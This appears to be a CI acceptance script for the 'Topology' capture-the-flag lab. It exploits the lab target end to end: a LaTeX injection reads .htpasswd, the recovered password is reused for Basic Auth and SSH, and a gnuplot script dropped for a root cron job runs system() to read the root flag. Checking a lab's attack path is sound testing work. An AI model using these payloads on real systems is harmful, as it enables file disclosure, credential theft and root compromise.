#!/usr/bin/env python3
"""Network-only acceptance for the original Topology attack path."""
from __future__ import annotations
import base64, os, re, subprocess, time
from urllib.error import HTTPError
from urllib.parse import quote
from urllib.request import Request, urlopen

BASE = os.environ.get("TARGET_URL", "http://127.0.0.1:18080").rstrip("/")
SSH_PORT = os.environ.get("SSH_PORT", "10022")
STAGE = os.environ.get("CHALLENGE_STAGE", "root")
FLAGS = {"web": os.environ["EXPECTED_WEB_FLAG"], "user": os.environ["EXPECTED_USER_FLAG"], "root": os.environ["EXPECTED_ROOT_FLAG"]}
if STAGE not in {"web", "user", "root"}: raise SystemExit("CHALLENGE_STAGE must be web, user or root")

def request(path: str, host: str, headers: dict | None = None):
    merged = {"Host": host}; merged.update(headers or {})
    req = Request(BASE + path, headers=merged)
    try:
        with urlopen(req, timeout=20) as response: return response.status, dict(response.headers.items()), response.read()
    except HTTPError as error: return error.code, dict(error.headers.items()), error.read()

def ssh(command: str) -> str:
    env = os.environ.copy(); env["SSHPASS"] = "calculus20"
    result = subprocess.run(["sshpass","-e","ssh","-p",SSH_PORT,"-o","BatchMode=no","-o","StrictHostKeyChecking=no","-o","UserKnownHostsFile=/dev/null","-o","LogLevel=ERROR","-o","ConnectTimeout=10","vdaisley@127.0.0.1",command], env=env, capture_output=True, text=True, timeout=25)
    if result.returncode != 0: raise AssertionError("SSH command failed: " + result.stderr[-500:])
    return result.stdout.strip()

def ocr_png(image: bytes) -> str:
    result = subprocess.run(["tesseract","stdin","stdout","--psm","6"], input=image, capture_output=True, timeout=30)
    if result.returncode != 0: raise AssertionError("Tesseract could not inspect the LaTeX-rendered image")
    return re.sub(r"\s+","",result.stdout.decode("utf-8","replace"))

def web_stage():
    status, _, home = request("/", "topology.ttp"); assert status == 200 and b"Topology Group" in home
    status, _, page = request("/equation.php", "latex.topology.ttp"); assert status == 200 and b"LaTeX Equation Generator" in page
    payload = r"$\lstinputlisting{/var/www/dev/.htpasswd}$"
    status, headers, image = request("/equation.php?eqn=" + quote(payload, safe=""), "latex.topology.ttp")
    assert status == 200 and headers.get("Content-Type","").startswith("image/png")
    assert image.startswith(b"\x89PNG\r\n\x1a\n"), "LaTeX renderer did not return PNG"
    extracted = ocr_png(image)
    assert "vdaisley:" in extracted and "$apr1$" in extracted and "1ONUB/S2" in extracted, "LFI did not reveal the original APR1 password file: " + extracted[:400]
    status, _, denied = request("/", "dev.topology.ttp"); assert status == 401, f"dev should require Basic Auth, got {status}"
    auth = "Basic " + base64.b64encode(b"vdaisley:calculus20").decode("ascii")
    status, _, dev = request("/", "dev.topology.ttp", {"Authorization":auth}); assert status == 200 and b"Klein&amp;Daisley TopSoft." in dev and b"LaTeX Equation Generator" in dev and b"PHPMyRefDB" in dev
    status, _, flag = request("/verification.txt", "dev.topology.ttp", {"Authorization":auth})
    assert status == 200 and FLAGS["web"].encode() in flag
    print("PASS: LaTeX file read -> APR1 hash -> protected dev site -> exact Web Flag", flush=True)

def user_stage():
    lines = ssh("id -un && cat /home/vdaisley/user.txt").splitlines()
    assert lines == ["vdaisley", FLAGS["user"]], "SSH credential reuse did not yield the exact User Flag"
    print("PASS: reused credential -> SSH vdaisley -> exact User Flag", flush=True)

def root_stage():
    script = ('system("id > /tmp/ttp-topology-root-proof");\n' 'system("cat /root/root.txt >> /tmp/ttp-topology-root-proof");\n').encode()
    encoded = base64.b64encode(script).decode("ascii")
    ssh("printf '%s' '" + encoded + "' | base64 -d > /opt/gnuplot/ttp-ci-proof.plt && chmod 0644 /opt/gnuplot/ttp-ci-proof.plt")
    proof = ""; deadline = time.monotonic() + 95
    while time.monotonic() < deadline:
        proof = ssh("cat /tmp/ttp-topology-root-proof 2>/dev/null || true")
        if "uid=0(root)" in proof and FLAGS["root"] in proof: break
        time.sleep(5)
    if "uid=0(root)" not in proof or FLAGS["root"] not in proof:
        raise AssertionError("Root cron did not execute the player's .plt file as UID 0: " + proof[:500])
    # The disposable target is removed by CI; the proof file is root-owned under /tmp.
    print("PASS: writable .plt -> real root cron -> gnuplot system() -> exact Root Flag", flush=True)

def main():
    web_stage()
    if STAGE == "web": print("TOPOLOGY_WEB_STAGE=PASS"); return
    user_stage()
    if STAGE == "user": print("TOPOLOGY_USER_STAGE=PASS"); return
    root_stage()
    print("TOPOLOGY_ROOT_STAGE=PASS (Web + User + Root Flags)")

if __name__ == "__main__": main()
